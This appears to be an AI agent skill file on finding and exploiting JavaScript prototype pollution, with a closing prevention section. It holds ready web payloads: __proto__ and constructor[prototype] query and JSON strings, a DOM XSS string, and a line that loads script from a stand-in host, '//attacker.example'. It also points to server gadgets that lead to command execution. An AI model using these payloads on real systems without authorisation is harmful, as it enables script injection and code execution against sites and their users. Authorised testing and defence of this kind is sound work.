---
name: prototype-pollution
description: "Find and exploit client-side and server-side prototype pollution: URL/JSON/postMessage sources, __proto__/constructor/prototype keys, DOM/script gadgets, detection, and prevention. Use when JS objects are recursively merged or parsed from user input."
---

# Prototype pollution

Prototype pollution adds attacker-controlled properties to JavaScript object
prototypes (usually `Object.prototype`). It becomes exploitable when a
prototype-inherited property is later used by app/library code in a dangerous
way (gadget -> sink).

Related skills: `dom-xss-hunting`, `xss-filter-evasion`, `api-testing`.

## 1. Core model

1. **Source**: user-controllable input that gets merged/parsed into objects:
   - URL query/hash: `?__proto__[property]=value`,
     `?__proto__.property=value`, nested brackets
   - JSON: `{"__proto__":{"property":"value"}}` (JSON.parse creates own
     `__proto__` key)
   - Web messages (`postMessage`), cookies, localStorage, config APIs
   - Keys like `constructor[prototype][property]` when `__proto__` is filtered
2. **Gadget**: a property the app/library reads from an object without defining
   it on the object itself, e.g. `config.transport_url || defaults.transport_url`
3. **Sink**: where that value causes impact: `innerHTML`, `document.write`,
   `eval`, `script.src`, `fetch`/XHR URL, `location`, shell/file APIs on server.

Functions vulnerable to prototype pollution often recursively merge objects or
use `Object.assign`/deep-set libraries without checking `__proto__`,
`constructor`, `prototype`.

## 2. Client-side testing

Inject candidate properties and check whether they appear on `Object.prototype`
via DevTools/`bctl eval`:

```js
// in page after loading a polluted URL
Object.prototype.polluted
({}).polluted
```

Try query/hash payloads:

```text
?__proto__[polluted]=yes
?__proto__.polluted=yes
?constructor[prototype][polluted]=yes
```

Hash variant: `#__proto__[polluted]=yes`. JSON body in APIs/`postMessage`:

```json
{"__proto__":{"polluted":"yes"}}
```

If `__proto__` keys are stripped, try `constructor.prototype`, duplicate/nested
keys, URL encoding, or alternate merge endpoints.

### Finding gadgets

- Run DOM Invader's prototype pollution scan/gadget scan (Burp browser) or
  inspect scripts for property reads passed to sinks.
- Common gadget patterns:
  - `config.someOption` used in `script.src`, `innerHTML`, `fetch`, `location`
  - jQuery/AJAX options (`url`, `dataType`, `beforeSend`)
  - `Object.prototype` properties like `transport_url`, `src`, `href`, `html`,
    `template`, `env`, `shell`, `NODE_OPTIONS`
- DOM XSS example:
  ```text
  ?__proto__[transport_url]=data:,alert(1);//
  ```
  or `?__proto__[transport_url]=//attacker.example` if page does
  `script.src = transport_url + '/example.js'`.

Serve the gadget property via the polluted source; trigger the code path that
reads it. Use a marker/DOM mutation first, then `alert(document.domain)`.

## 3. Server-side testing

Server-side prototype pollution can alter app behavior (status codes, JSON,
errors) or lead to RCE via child_process/env/shell options.

Detect by injecting unique properties and observing:

- Response status/body/JSON spacing/headers change (e.g. `status=510`,
  `json spaces`, `exposedHeaders`, `content-type`).
- Try `?__proto__[status]=510`, `?__proto__[json spaces]=10`,
  `?__proto__[isAdmin]=true`; compare baseline vs polluted.
- Look for property reflection or error differences.
- Then find server gadgets:
  - `child_process` options (`shell`, `argv0`, `env`, `NODE_OPTIONS`) ->
    command execution in Node apps
  - Template engines/config/URL fetch options -> file read/SSRF
- Use OAST/collaborator for blind confirmation and exfiltration.

## 4. Verification

Show pollution first (property present on prototype / behavior change), then a
minimal controlled impact (DOM mutation alert, file read, command id). Use
canary values and clean up if possible.

## 5. Prevention

- Reject/blocklist `__proto__`, `constructor`, `prototype` keys in user input
  and recursive merge functions; allowlist expected keys.
- Use `Object.create(null)` / `Map` / `Set` for dictionaries; avoid merging
  untrusted objects into prototypes.
- Use safe merge libraries and keep them patched; validate with schema.
- Freeze prototypes (`Object.freeze(Object.prototype)`) where feasible (can
  break dependencies; defense-in-depth).
- Never pass untrusted objects as options to `child_process`/sensitive APIs;
  validate/allowlist options.
